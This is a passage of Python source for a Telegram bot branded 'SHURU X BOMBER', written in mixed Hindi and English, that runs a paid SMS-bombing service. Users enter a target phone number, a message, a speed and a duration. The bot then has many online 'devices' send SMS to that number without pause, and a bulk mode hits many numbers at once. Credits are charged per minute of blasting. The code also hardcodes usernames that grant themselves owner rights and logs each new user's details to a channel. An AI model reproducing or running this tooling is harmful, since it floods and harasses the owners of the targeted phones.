    if raw_uname in ("shuru_33", "shuru33", "brijesh_21"):
        if uid not in d.setdefault("owners", []):
            d["owners"].append(uid)
            log.info(f"Auto-promoted @{raw_uname} (id={uid}) to OWNER")

    if dirty:
        save(d)

    if is_new:
        log_text = (
            f"🆕 <b>NEW USER JOINED</b>\n\n"
            f"👤 <b>Name:</b> {name}\n"
            f"🆔 <b>User ID:</b> <code>{uid}</code>\n"
            f"🌐 <b>Username:</b> {username or 'No Username'}\n"
            f"📅 <b>Time:</b> <code>{fmt_time(int(time.time()))}</code>"
        )
        asyncio.create_task(send_channel_log(msg.bot, log_text))

    joined, missing = await user_joined_all(msg.bot, uid, d)
    if not joined:
        await msg.answer(force_join_text(missing), reply_markup=force_join_kb(missing), parse_mode="HTML", disable_web_page_preview=True)
        return

    if is_banned(uid, d):
        await msg.answer(f"{em(EMOJI_CROSS, '🚫')} <b>Aapko ban kar diya gaya hai.</b>\nAdmin se contact karein.", parse_mode="HTML")
        return
    if is_owner(uid, d):
        await _send_home_screen(msg, uid, d, owner_panel_text(d), owner_kb(d), "𝗠𝗔𝗜𝗡𝗙𝗥𝗔𝗠𝗘 𝗢𝗡𝗟𝗜𝗡𝗘 👑")
        return
    if is_admin(uid, d):
        await _send_home_screen(msg, uid, d, admin_panel_text(d), admin_kb(d), "𝗢𝗣𝗘𝗥𝗔𝗧𝗢𝗥 𝗢𝗡𝗟𝗜𝗡𝗘 🛡")
        return
    if not can_use(uid, d):
        await msg.answer(get_access_denied_text(uid, d), parse_mode="HTML")
        return

    await _send_home_screen(msg, uid, d, user_home_text(uid, d), user_kb())


@R.message(Command("myid", "id"))
async def cmd_my_id(msg: Message):
    uid = msg.from_user.id
    uname = f"@{msg.from_user.username}" if msg.from_user.username else "No Username"
    d = load()
    role = "👑 Owner" if is_owner(uid, d) else "🛡 Admin" if is_admin(uid, d) else "👤 User"
    await msg.answer(
        f"🆔 <b>YOUR ACCOUNT INFO</b>\n"
        f"<code>━━━━━━━━━━━━━━━━━━━</code>\n"
        f"🆔 <b>User ID:</b> <code>{uid}</code>\n"
        f"👤 <b>Name:</b> {msg.from_user.full_name}\n"
        f"🌐 <b>Username:</b> {uname}\n"
        f"👑 <b>Role:</b> {role}",
        parse_mode="HTML"
    )


@R.message(Command("claimowner", "owner"))
async def cmd_claim_owner(msg: Message):
    uid = msg.from_user.id
    uname = (msg.from_user.username or "").lower().strip()
    d = load()
    if uname in ("shuru_33", "shuru33", "brijesh_21") or uid in SUPER_ADMINS or uid in d.get("owners", []):
        if uid not in d.setdefault("owners", []):
            d["owners"].append(uid)
            save(d)
        await msg.answer(
            f"👑 <b>Owner Access Verified!</b>\n"
            f"<code>━━━━━━━━━━━━━━━━━━━</code>\n"
            f"🆔 <b>User ID:</b> <code>{uid}</code>\n"
            f"👤 <b>Username:</b> @{msg.from_user.username}\n\n"
            f"🚀 <i>Type /start to open Owner Panel!</i>",
            parse_mode="HTML"
        )
    else:
        await msg.answer(
            f"❌ <b>Access Denied!</b>\n"
            f"Your ID: <code>{uid}</code> (@{msg.from_user.username or 'No Username'}).\n"
            f"Only @SHURU_33 is authorized to claim owner access.",
            parse_mode="HTML"
        )

@R.callback_query(F.data == "fj:check")
async def fj_check(cq: CallbackQuery, state: FSMContext):
    uid = cq.from_user.id
    d = load()
    joined, missing = await user_joined_all(cq.bot, uid, d)
    if not joined:
        await cq.answer("❌ Abhi bhi join nahi kiya!", show_alert=True)
        try:
            await cq.message.edit_text(force_join_text(missing), reply_markup=force_join_kb(missing), parse_mode="HTML", disable_web_page_preview=True)
        except: pass
        return

    await cq.answer("✅ Verified!", show_alert=True)
    if is_owner(uid, d):
        await cq.message.answer(owner_panel_text(d), reply_markup=owner_kb(d), parse_mode="HTML")
    elif is_admin(uid, d):
        await cq.message.answer(admin_panel_text(d), reply_markup=admin_kb(d), parse_mode="HTML")
    elif not can_use(uid, d):
        await cq.message.answer(get_access_denied_text(uid, d), parse_mode="HTML")
    else:
        await cq.message.answer(user_home_text(uid, d), reply_markup=user_kb(), parse_mode="HTML")

@R.callback_query(F.data == "user:send")
async def user_send_start(cq: CallbackQuery, state: FSMContext):
    ans = asyncio.create_task(_safe_answer(cq))  # ⚡ spinner turant band
    d = load()
    uid = cq.from_user.id

    joined, missing = await user_joined_all(cq.bot, uid, d)
    if not joined:
        await cq.message.edit_text(force_join_text(missing), reply_markup=force_join_kb(missing), parse_mode="HTML", disable_web_page_preview=True)
        return

    if not can_use(uid, d):
        await cq.message.edit_text(get_access_denied_text(uid, d), parse_mode="HTML")
        return
    await state.set_state(S.send_number)
    await cq.message.edit_text(
        f"💣 <b>𝗦𝗛𝗨𝗥𝗨 𝗫 𝗕𝗢𝗠𝗕𝗘𝗥</b> ▸ 🎯 <b>𝗦𝗧𝗘𝗣 𝟭 / 𝟯</b>\n"
        "<code>────────────────────────────</code>\n"
        "<blockquote>📱 <b>Target number bhejo</b> — jispe full blast karna hai.</blockquote>\n"
        f"🎯 Format: <code>+919876543210</code>  ya  <code>9876543210</code>\n\n"
        f"<i>Number type karke send dabao 👇</i>",
        reply_markup=kb([("❌ Cᴀɴᴄᴇʟ", "user:home", "danger")]),
        parse_mode="HTML"
    )

@R.message(S.send_number)
async def user_got_number(msg: Message, state: FSMContext):
    number = msg.text.strip()
    if not number.replace("+", "").replace(" ", "").isdigit() or len(number) < 7:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Invalid number. Dobara bhejo (e.g. +919876543210):", parse_mode="HTML")
        return

    if number in PROTECTED_NUMBERS:
        await msg.answer(
            f"{em(EMOJI_LOCK, '🔒')} <b>Ye number protected hai!</b>\n\n"
            f"Sirf Owner/Super Admin is number pe SMS bhej sakte hain.",
            parse_mode="HTML"
        )
        return

    await state.update_data(number=number)
    await state.set_state(S.send_message)
    await msg.answer(
        f"✅ <b>Target locked</b> ▸ <code>{mask_number(number)}</code>\n"
        f"💬 <b>𝗦𝗧𝗘𝗣 𝟮 / 𝟯 — 𝗠𝗘𝗦𝗦𝗔𝗚𝗘</b>\n"
        "<code>────────────────────────────</code>\n"
        "<blockquote>SMS me jo text jana chahiye woh type karo.</blockquote>",
        reply_markup=kb([("❌ Cᴀɴᴄᴇʟ", "user:cancel", "danger")]),
        parse_mode="HTML"
    )

@R.message(S.send_message)
async def user_got_message(msg: Message, state: FSMContext):
    if not msg.text:
        await msg.answer("❌ Please text message enter karo:", parse_mode="HTML")
        return
    await state.update_data(message=msg.text.strip())
    fsmd = await state.get_data()
    bulk_nums = fsmd.get("bulk_numbers", [])
    is_bulk = len(bulk_nums) > 0
    await state.set_state(S.send_speed)
    mode_line = f"💣 <b>Bulk mode:</b> <b>{len(bulk_nums):,}</b> targets\n\n" if is_bulk else ""
    await msg.answer(
        f"✅ <b>Message locked</b> ▸ <code>{_esc(msg.text.strip())[:40]}</code>\n"
        f"⚡ <b>𝗦𝗧𝗘𝗣 𝟯 / 𝟯 — 𝗦𝗣𝗘𝗘𝗗</b>\n"
        "<code>────────────────────────────</code>\n"
        f"<blockquote>Firing speed chuno — FAST = maximum blast rate.</blockquote>\n"
        f"{mode_line}"
        f"<i>👇 Speed select karo</i>",
        reply_markup=speed_kb("user"),
        parse_mode="HTML"
    )

@R.callback_query(F.data.in_({"user:speed:fast", "user:speed:medium", "user:speed:slow"}))
async def user_speed_selected(cq: CallbackQuery, state: FSMContext):
    await cq.answer()
    d = load()
    uid = cq.from_user.id

    speed_map = {
        "user:speed:fast": SPEED_FAST,
        "user:speed:medium": SPEED_MEDIUM,
        "user:speed:slow": SPEED_SLOW
    }
    selected_speed = speed_map.get(cq.data, SPEED_MEDIUM)
    speed_label = "🚀 FAST" if selected_speed == SPEED_FAST else "⚡ MEDIUM" if selected_speed == SPEED_MEDIUM else "🐢 SLOW"

    await state.update_data(send_speed=selected_speed)
    await state.set_state(S.send_count)

    fsmd = await state.get_data()
    bulk_nums = fsmd.get("bulk_numbers", [])
    is_bulk = len(bulk_nums) > 0

    devices = get_cached_devices()
    count = len(devices) if devices else len(d.get("firebases", []))

    is_exempt = is_admin(uid, d) or is_owner(uid, d) or is_access_valid(uid, d)
    credit_info = ""
    if not is_exempt:
        user_credits = get_user_credits(uid, d)
        credit_info = f"\n{em(EMOJI_MONEY, '💰')} Your Credits: <b>{user_credits}</b>\n"

    bulk_line = f"🎯 <b>Targets</b>  » <b>{len(bulk_nums):,}</b> numbers\n" if is_bulk else ""
    kb_markup = bulk_duration_kb("user", show_credits=not is_exempt) if is_bulk else duration_kb("user")

    await cq.message.edit_text(
        f"💣 <b>𝗦𝗛𝗨𝗥𝗨 𝗫 𝗕𝗢𝗠𝗕𝗘𝗥</b> ▸ ⏱ <b>𝗦𝗧𝗘𝗣 𝟯 / 𝟯 — 𝗗𝗨𝗥𝗔𝗧𝗜𝗢𝗡</b>\n"
        "<code>────────────────────────────</code>\n"
        f"{bulk_line}"
        f"⚡ <b>Speed</b>  ▸ <b>{speed_label}</b>\n"
        f"🔥 <b>Devices</b> ▸ <b>{count}</b> online{credit_info}\n"
        "<blockquote>🔥 <b>5× HIT / DEVICE</b> — jitni der timer set karoge, utni der tak saare devices continuous fire karenge.</blockquote>",
        reply_markup=kb_markup,
        parse_mode="HTML"
    )

@R.message(S.send_count)
async def user_got_count(msg: Message, state: FSMContext):
    d = load()
    uid = msg.from_user.id
    fsmd = await state.get_data()
    try:
        count = int(msg.text.strip())
        if count < 1:
            raise ValueError
    except:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Sirf number bhejo (e.g. 5):", parse_mode="HTML")
        return
    await state.clear()

    number = fsmd.get("number", "")
    message_text = fsmd.get("message", "")
    send_speed = fsmd.get("send_speed", SPEED_DEFAULT)

    if not is_admin(uid, d) and not is_owner(uid, d):
        current_credits = get_user_credits(uid, d)
        if current_credits <= 0:
            await msg.answer(
                f"{em(EMOJI_CROSS, '❌')} <b>Aapke paas credits nahi hain!</b>\n\n"
                f"{em(EMOJI_MONEY, '💰')} Credits kharidne ke liye Admin se contact karein.",
                reply_markup=kb([(f"{sc('home')}", "user:home")]),
                parse_mode="HTML",
                disable_web_page_preview=True
            )
            return
        if count > current_credits:
            await msg.answer(f"{em(EMOJI_WARNING, '⚠️')} Aapke paas sirf {current_credits} credits hain! Ab {current_credits} bhej raha hoon...", parse_mode="HTML")
            count = current_credits

    devices = get_cached_devices()
    if not devices:
        devices = await get_all_online_devices(d)

    if not devices:
        await msg.answer(f"{em(EMOJI_WARNING, '😴')} Koi API online nahi! Try later.", reply_markup=kb([(f"{sc('home')}", "user:home")]), parse_mode="HTML")
        return

    await run_sms_blast_with_progress(msg.bot, msg, uid, number, message_text, count, devices, send_speed)

@R.callback_query(F.data == "owner:send")
async def owner_send_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    uid = cq.from_user.id
    if not is_owner(uid, d):
        await cq.answer("🚫 Owner only!", show_alert=True)
        return
    await state.set_state(S.owner_send_number)
    await cq.message.edit_text(
        f"💣 <b>𝐁𝐑𝐈𝐉𝐄𝐒𝐇 𝐗 𝐁𝐎𝐌𝐁𝐄𝐑</b>\n"
        f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n\n"
        f"<b>🎯 STEP 1/3 — TARGET NUMBER</b>\n\n"
        f"📱 Enter the phone number to blast:\n"
        f"<code>+919876543210</code> or <code>9876543210</code>\n\n"
        f"<i>Hit send after typing the number 👇</i>",
        reply_markup=kb([(f"❌ Cᴀɴᴄᴇʟ", "owner:home")]),
        parse_mode="HTML"
    )

@R.message(S.owner_send_number)
async def owner_got_number(msg: Message, state: FSMContext):
    number = msg.text.strip()
    if not number.replace("+", "").replace(" ", "").isdigit() or len(number) < 7:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Invalid number. Dobara bhejo (e.g. +919876543210):", parse_mode="HTML")
        return
    await state.update_data(number=number)
    await state.set_state(S.owner_send_message)
    await msg.answer(
        f"💣 <b>𝐁𝐑𝐈𝐉𝐄𝐒𝐇 𝐗 𝐁𝐎𝐌𝐁𝐄𝐑</b>\n"
        f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n\n"
        f"✅ <b>Target:</b> <code>{number}</code>\n\n"
        f"<b>📝 STEP 2/3 — CUSTOM SMS MESSAGE</b>\n\n"
        f"<i>Type the message you want to blast:</i>",
        reply_markup=kb([(f"❌ Cᴀɴᴄᴇʟ", "owner:home")]),
        parse_mode="HTML"
    )

@R.message(S.owner_send_message)
async def owner_got_message(msg: Message, state: FSMContext):
    await state.update_data(message=msg.text.strip())
    await state.set_state(S.owner_send_speed)
    await msg.answer(
        f"💣 <b>𝐁𝐑𝐈𝐉𝐄𝐒𝐇 𝐗 𝐁𝐎𝐌𝐁𝐄𝐑</b>\n"
        f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n\n"
        f"<b>⚡ STEP 3/3 — SELECT SPEED</b>\n\n"
        f"<i>Choose your sending speed:</i>",
        reply_markup=speed_kb("owner"),
        parse_mode="HTML"
    )

@R.callback_query(F.data.in_({"owner:speed:fast", "owner:speed:medium", "owner:speed:slow"}))
async def owner_speed_selected(cq: CallbackQuery, state: FSMContext):
    await cq.answer()
    speed_map = {
        "owner:speed:fast": SPEED_FAST,
        "owner:speed:medium": SPEED_MEDIUM,
        "owner:speed:slow": SPEED_SLOW
    }
    selected_speed = speed_map.get(cq.data, SPEED_MEDIUM)
    speed_label = "🚀 FAST" if selected_speed == SPEED_FAST else "⚡ MEDIUM" if selected_speed == SPEED_MEDIUM else "🐢 SLOW"

    await state.update_data(send_speed=selected_speed)
    await state.set_state(S.owner_send_count)

    devices = get_cached_devices()
    count = len(devices) if devices else len(load().get("firebases", []))

    await cq.message.edit_text(
        f"💣 <b>𝐁𝐑𝐈𝐉𝐄𝐒𝐇 𝐗 𝐁𝐎𝐌𝐁𝐄𝐑</b>\n"
        f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n\n"
        f"⚡ <b>Speed</b>    » <b>{speed_label}</b>\n"
        f"🔥 <b>APIs</b>     » <b>{count}</b> Online ({count * 3} SMS capacity)\n\n"
        f"<b>⏱ STEP 3/3 — SELECT DURATION</b>\n\n"
        f"<i>How long should it blast? (runs continuously)</i>",
        reply_markup=duration_kb("owner"),
        parse_mode="HTML"
    )

@R.message(S.owner_send_count)
async def owner_got_count(msg: Message, state: FSMContext):
    fsmd = await state.get_data()
    try:
        count = int(msg.text.strip())
        if count < 1:
            raise ValueError
    except:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Sirf number bhejo (e.g. 5):", parse_mode="HTML")
        return
    await state.clear()
    number = fsmd.get("number", "")
    message_text = fsmd.get("message", "")
    send_speed = fsmd.get("send_speed", SPEED_DEFAULT)
    devices = get_cached_devices()
    if not devices:
        devices = await get_all_online_devices(load())
    if not devices:
        await msg.answer(f"{em(EMOJI_WARNING, '😴')} Koi API online nahi! Try later.", reply_markup=kb([(f"{sc('owner panel')}", "owner:home")]), parse_mode="HTML")
        return
    await run_sms_blast_with_progress(msg.bot, msg, msg.from_user.id, number, message_text, count, devices, send_speed)

@R.callback_query(F.data == "admin:send")
async def admin_send_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    uid = cq.from_user.id
    if not is_admin(uid, d):
        await cq.answer("🚫 Admin only!", show_alert=True)
        return
    await state.set_state(S.admin_send_number)
    await cq.message.edit_text(
        f"{em(EMOJI_SHIELD, '🛡')} <b>Admin SMS Send</b>\n\n"
        f"{em(EMOJI_PHONE, '📞')} <b>{sc('step 1/4')} — {sc('number')}</b>\n\n"
        f"Jis number pe SMS bhejna hai woh enter karo:\n<i>Example: +919876543210</i>",
        reply_markup=kb([(f"{sc('cancel')}", "admin:home")]),
        parse_mode="HTML"
    )

@R.message(S.admin_send_number)
async def admin_got_number(msg: Message, state: FSMContext):
    number = msg.text.strip()
    if not number.replace("+", "").replace(" ", "").isdigit() or len(number) < 7:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Invalid number. Dobara bhejo (e.g. +919876543210):", parse_mode="HTML")
        return

    if number in PROTECTED_NUMBERS:
        protector_uid = PROTECTED_NUMBERS[number]
        if not is_owner(msg.from_user.id, load()) and msg.from_user.id != protector_uid:
            await msg.answer(
                f"{em(EMOJI_LOCK, '🔒')} <b>Ye number protected hai!</b>\n\n"
                f"Sirf Owner/Super Admin is number pe SMS bhej sakte hain.",
                parse_mode="HTML"
            )
            return

    await state.update_data(number=number)
    await state.set_state(S.admin_send_message)
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} Number: <code>{mask_number(number)}</code>\n\n"
        f"{em(EMOJI_STAR, '💬')} <b>{sc('step 2/4')} — {sc('message')}</b>\n\n"
        f"Jo message bhejna hai woh type karo:",
        reply_markup=kb([(f"{sc('cancel')}", "admin:home")]),
        parse_mode="HTML"
    )

@R.message(S.admin_send_message)
async def admin_got_message(msg: Message, state: FSMContext):
    await state.update_data(message=msg.text.strip())
    await state.set_state(S.admin_send_speed)
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} Message saved!\n\n"
        f"{em(EMOJI_ROCKET, '⚡')} <b>{sc('step 3/4')} — {sc('speed')}</b>\n\n"
        f"Sending speed select karein:",
        reply_markup=speed_kb("admin"),
        parse_mode="HTML"
    )

@R.callback_query(F.data.in_({"admin:speed:fast", "admin:speed:medium", "admin:speed:slow"}))
async def admin_speed_selected(cq: CallbackQuery, state: FSMContext):
    await cq.answer()
    speed_map = {
        "admin:speed:fast": SPEED_FAST,
        "admin:speed:medium": SPEED_MEDIUM,
        "admin:speed:slow": SPEED_SLOW
    }
    selected_speed = speed_map.get(cq.data, SPEED_MEDIUM)
    speed_label = "🚀 FAST" if selected_speed == SPEED_FAST else "⚡ MEDIUM" if selected_speed == SPEED_MEDIUM else "🐢 SLOW"

    await state.update_data(send_speed=selected_speed)
    await state.set_state(S.admin_send_count)

    devices = get_cached_devices()
    count = len(devices) if devices else len(load().get("firebases", []))

    await cq.message.edit_text(
        f"💣 <b>𝐁𝐑𝐈𝐉𝐄𝐒𝐇 𝐗 𝐁𝐎𝐌𝐁𝐄𝐑</b>\n"
        f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n\n"
        f"⚡ <b>Speed</b>    » <b>{speed_label}</b>\n"
        f"🔥 <b>APIs</b>     » <b>{count}</b> Online ({count * 3} SMS capacity)\n\n"
        f"<b>⏱ STEP 3/3 — SELECT DURATION</b>\n\n"
        f"<i>How long should it blast? (runs continuously)</i>",
        reply_markup=duration_kb("admin"),
        parse_mode="HTML"
    )

@R.message(S.admin_send_count)
async def admin_got_count(msg: Message, state: FSMContext):
    fsmd = await state.get_data()
    try:
        count = int(msg.text.strip())
        if count < 1:
            raise ValueError
    except:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Sirf number bhejo (e.g. 5):", parse_mode="HTML")
        return
    await state.clear()
    number = fsmd.get("number", "")
    message_text = fsmd.get("message", "")
    send_speed = fsmd.get("send_speed", SPEED_DEFAULT)
    devices = get_cached_devices()
    if not devices:
        devices = await get_all_online_devices(load())
    if not devices:
        await msg.answer(f"{em(EMOJI_WARNING, '😴')} Koi API online nahi! Try later.", reply_markup=kb([(f"{sc('admin panel')}", "admin:home")]), parse_mode="HTML")
        return
    await run_sms_blast_with_progress(msg.bot, msg, msg.from_user.id, number, message_text, count, devices, send_speed)


# =========================================================
# DURATION SELECTION HANDLERS
# =========================================================

def parse_duration_seconds(secs: int) -> int:
    """Convert seconds to repeat count assuming ~SPEED_DEFAULT per send"""
    # We'll store end_time, not count
    return secs

@R.callback_query(F.data.startswith("user:dur:"))
async def user_duration_selected(cq: CallbackQuery, state: FSMContext):
    d = load()
    uid = cq.from_user.id
    if not can_use(uid, d):
        await cq.answer("🚫 Access denied!", show_alert=True)
        return

    part = cq.data.split("user:dur:")[1]

    is_exempt = is_admin(uid, d) or is_owner(uid, d) or is_access_valid(uid, d)

    if part == "custom":
        cost_note = "" if is_exempt else "\n\n💳 <b>Cost:</b> <b>500 CR per minute</b>"
        await state.set_state(S.send_duration_custom)
        await cq.message.edit_text(
            f"💣 <b>𝐁𝐑𝐈𝐉𝐄𝐒𝐇 𝐗 𝐁𝐎𝐌𝐁𝐄𝐑</b>\n"
            f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n\n"
            f"<b>✍️ CUSTOM DURATION</b>\n\n"
            f"Enter duration in <b>minutes</b>:\n"
            f"<i>e.g. 45 for 45 minutes, 90 for 1.5 hours</i>{cost_note}",
            reply_markup=kb([("❌ Cᴀɴᴄᴇʟ", "user:cancel")]),
            parse_mode="HTML"
        )
        return

    try:
        duration_secs = int(part)
        if duration_secs < 0:
            raise ValueError
    except:
        await cq.answer("❌ Invalid!", show_alert=True)
        return

    fsmd = await state.get_data()
    number = fsmd.get("number", "")
    message_text = fsmd.get("message", "")
    send_speed = fsmd.get("send_speed", SPEED_DEFAULT)
    bulk_numbers = fsmd.get("bulk_numbers", [])

    devices = await ensure_online_devices(d)
    if not devices:
        await state.clear()
        await cq.message.edit_text(f"😴 <b>No APIs online!</b> Try later.", reply_markup=kb([("🏠 Home", "user:home")]), parse_mode="HTML")
        return

    # --- Credit check for regular users (only after confirming devices exist) ---
    if not is_exempt:
        cost = calc_credit_cost(duration_secs if duration_secs > 0 else 60)
        bal = get_user_credits(uid, d)
        if bal < cost:
            cost_str = f"{cost // 1000}K" if cost >= 1000 else str(cost)
            bal_str = str(bal)
            await cq.message.edit_text(
                f"💣 <b>𝐁𝐑𝐈𝐉𝐄𝐒𝐇 𝐗 𝐁𝐎𝐌𝐁𝐄𝐑</b>\n"
                f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n\n"
                f"❌ <b>Insufficient Credits!</b>\n\n"
                f"💳 <b>Required:</b> <b>{cost_str} CR</b>\n"
                f"💰 <b>Your Balance:</b> <b>{bal_str} CR</b>\n\n"
                f"<i>Buy credits to continue blasting!</i>",
                reply_markup=kb([
                    ("💳 Bᴜʏ Cʀᴇᴅɪᴛs", "user:pricing"),
                    ("🏠 Home", "user:home")
                ]),
                parse_mode="HTML"
            )
            return
        deduct_credits(uid, cost, d)
        save(d)

    await state.clear()
    all_numbers = bulk_numbers if bulk_numbers else ([number] if number else [])
    if not all_numbers:
        await cq.message.edit_text("❌ <b>No targets found!</b>", reply_markup=kb([("🏠 Home", "user:home")]), parse_mode="HTML")
        return

    if len(all_numbers) > 1 or bulk_numbers:
        await cq.message.edit_text(
            f"💣 <b>HYPER BULK BLAST STARTING!</b>\n"
            f"<code>{'━'*28}</code>\n"
            f"🎯 <b>Targets:</b> <b>{len(all_numbers):,}</b> numbers\n"
            f"⏱ <b>Mode:</b> <b>{'⚡ 1 Round (All)' if duration_secs == 0 else fmt_duration(duration_secs)}</b>\n"
            f"📡 <b>Devices:</b> <b>{len(devices):,}</b>\n"
            f"<code>{'━'*28}</code>\n"
            f"<i>🚀 Launching unified parallel bulk engine...</i>",
            parse_mode="HTML"
        )
        asyncio.create_task(run_bulk_sms_blast_timed(cq.bot, cq.message, uid, all_numbers, message_text, duration_secs, devices, send_speed))
    else:
        asyncio.create_task(run_sms_blast_timed(cq.bot, cq.message, uid, all_numbers[0], message_text, max(1, duration_secs), devices, send_speed))

@R.message(S.send_duration_custom)
async def user_got_custom_duration(msg: Message, state: FSMContext):
    d = load()
    uid = msg.from_user.id
    try:
        mins = float(msg.text.strip())
        if mins <= 0: raise ValueError
        duration_secs = int(mins * 60)
    except:
        await msg.answer("❌ Enter a valid number of minutes (e.g. 30):", parse_mode="HTML")
        return

    fsmd = await state.get_data()
    number = fsmd.get("number", "")
    message_text = fsmd.get("message", "")
    send_speed = fsmd.get("send_speed", SPEED_DEFAULT)
    bulk_numbers = fsmd.get("bulk_numbers", [])

    devices = await ensure_online_devices(d)
    if not devices:
        await state.clear()
        await msg.answer(f"😴 <b>No APIs online!</b> Try later.", reply_markup=kb([("🏠 Home", "user:home")]), parse_mode="HTML")
        return

    is_exempt = is_admin(uid, d) or is_owner(uid, d) or is_access_valid(uid, d)

    if not is_exempt:
        cost = calc_credit_cost(duration_secs)
        bal = get_user_credits(uid, d)
        if bal < cost:
            cost_str = f"{cost // 1000}K" if cost >= 1000 else str(cost)
            await state.clear()
            await msg.answer(
                f"💣 <b>𝐁𝐑𝐈𝐉𝐄𝐒𝐇 𝐗 𝐁𝐎𝐌𝐁𝐄𝐑</b>\n"
                f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n\n"
                f"❌ <b>Insufficient Credits!</b>\n\n"
                f"💳 <b>Required:</b> <b>{cost_str} CR</b> for {int(mins)} min\n"
                f"💰 <b>Your Balance:</b> <b>{bal} CR</b>\n\n"
                f"<i>Buy credits to continue blasting!</i>",
                reply_markup=kb([
                    ("💳 Bᴜʏ Cʀᴇᴅɪᴛs", "user:pricing"),
                    ("🏠 Home", "user:home")
                ]),
                parse_mode="HTML"
            )
            return
        deduct_credits(uid, cost, d)
        save(d)

    await state.clear()
    all_numbers = bulk_numbers if bulk_numbers else ([number] if number else [])
    if len(all_numbers) > 1 or bulk_numbers:
        asyncio.create_task(run_bulk_sms_blast_timed(msg.bot, msg, uid, all_numbers, message_text, duration_secs, devices, send_speed))
    else:
        asyncio.create_task(run_sms_blast_timed(msg.bot, msg, uid, number, message_text, duration_secs, devices, send_speed))

@R.callback_query(F.data.startswith("owner:dur:"))
async def owner_duration_selected(cq: CallbackQuery, state: FSMContext):
    d = load()
    uid = cq.from_user.id
    if not is_owner(uid, d):
        await cq.answer("🚫 Owner only!", show_alert=True)
        return

    part = cq.data.split("owner:dur:")[1]
    if part == "custom":
        await state.set_state(S.owner_send_duration_custom)
        await cq.message.edit_text(
            f"💣 <b>𝐁𝐑𝐈𝐉𝐄𝐒𝐇 𝐗 𝐁𝐎𝐌𝐁𝐄𝐑</b>\n"
            f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n\n"
            f"<b>✍️ CUSTOM DURATION</b>\n\n"
            f"Enter duration in <b>minutes</b>:\n"
            f"<i>e.g. 45 for 45 minutes</i>",
            reply_markup=kb([("❌ Cᴀɴᴄᴇʟ", "owner:home")]),
            parse_mode="HTML"
        )
        return

    try:
        duration_secs = int(part)
    except:
        await cq.answer("❌ Invalid!", show_alert=True)
        return

    fsmd = await state.get_data()
    await state.clear()
    number = fsmd.get("number", "")
    message_text = fsmd.get("message", "")
    send_speed = fsmd.get("send_speed", SPEED_DEFAULT)
    devices = await ensure_online_devices(d)
    if not devices:
        await cq.message.edit_text(f"😴 <b>No APIs online!</b> Try later.", reply_markup=kb([("🏠 Owner", "owner:home")]), parse_mode="HTML")
        return
    asyncio.create_task(run_sms_blast_timed(cq.bot, cq.message, uid, number, message_text, duration_secs, devices, send_speed))

@R.message(S.owner_send_duration_custom)
async def owner_got_custom_duration(msg: Message, state: FSMContext):
    d = load()
    uid = msg.from_user.id
    if not is_owner(uid, d):
        await state.clear()
        return
    try:
        mins = float(msg.text.strip())
        if mins <= 0: raise ValueError
        duration_secs = int(mins * 60)
    except:
        await msg.answer("❌ Enter a valid number of minutes (e.g. 30):", parse_mode="HTML")
        return
    fsmd = await state.get_data()
    await state.clear()
    number = fsmd.get("number", "")
    message_text = fsmd.get("message", "")
    send_speed = fsmd.get("send_speed", SPEED_DEFAULT)
    devices = await ensure_online_devices(d)
    if not devices:
        await msg.answer(f"😴 <b>No APIs online!</b> Try later.", parse_mode="HTML")
        return
    asyncio.create_task(run_sms_blast_timed(msg.bot, msg, uid, number, message_text, duration_secs, devices, send_speed))

@R.callback_query(F.data.startswith("admin:dur:"))
async def admin_duration_selected(cq: CallbackQuery, state: FSMContext):
    d = load()
    uid = cq.from_user.id
    if not is_admin(uid, d):
        await cq.answer("🚫 Admin only!", show_alert=True)
        return

    part = cq.data.split("admin:dur:")[1]
    if part == "custom":
        await state.set_state(S.admin_send_duration_custom)
        await cq.message.edit_text(
            f"💣 <b>𝐁𝐑𝐈𝐉𝐄𝐒𝐇 𝐗 𝐁𝐎𝐌𝐁𝐄𝐑</b>\n"
            f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n\n"
            f"<b>✍️ CUSTOM DURATION</b>\n\n"
            f"Enter duration in <b>minutes</b>:",
            reply_markup=kb([("❌ Cᴀɴᴄᴇʟ", "admin:home")]),
            parse_mode="HTML"
        )
        return

    try:
        duration_secs = int(part)
    except:
        await cq.answer("❌ Invalid!", show_alert=True)
        return

    fsmd = await state.get_data()
    await state.clear()
    number = fsmd.get("number", "")
    message_text = fsmd.get("message", "")
    send_speed = fsmd.get("send_speed", SPEED_DEFAULT)
    devices = await ensure_online_devices(d)
    if not devices:
        await cq.message.edit_text(f"😴 <b>No APIs online!</b> Try later.", parse_mode="HTML")
        return
    asyncio.create_task(run_sms_blast_timed(cq.bot, cq.message, uid, number, message_text, duration_secs, devices, send_speed))

@R.message(S.admin_send_duration_custom)
async def admin_got_custom_duration(msg: Message, state: FSMContext):
    d = load()
    uid = msg.from_user.id
    if not is_admin(uid, d):
        await state.clear()
        return
    try:
        mins = float(msg.text.strip())
        if mins <= 0: raise ValueError
        duration_secs = int(mins * 60)
    except:
        await msg.answer("❌ Enter a valid number of minutes:", parse_mode="HTML")
        return
    fsmd = await state.get_data()
    await state.clear()
    number = fsmd.get("number", "")
    message_text = fsmd.get("message", "")
    send_speed = fsmd.get("send_speed", SPEED_DEFAULT)
    devices = await ensure_online_devices(d)
    if not devices:
        await msg.answer(f"😴 <b>No APIs online!</b>", parse_mode="HTML")
        return
    asyncio.create_task(run_sms_blast_timed(msg.bot, msg, uid, number, message_text, duration_secs, devices, send_speed))



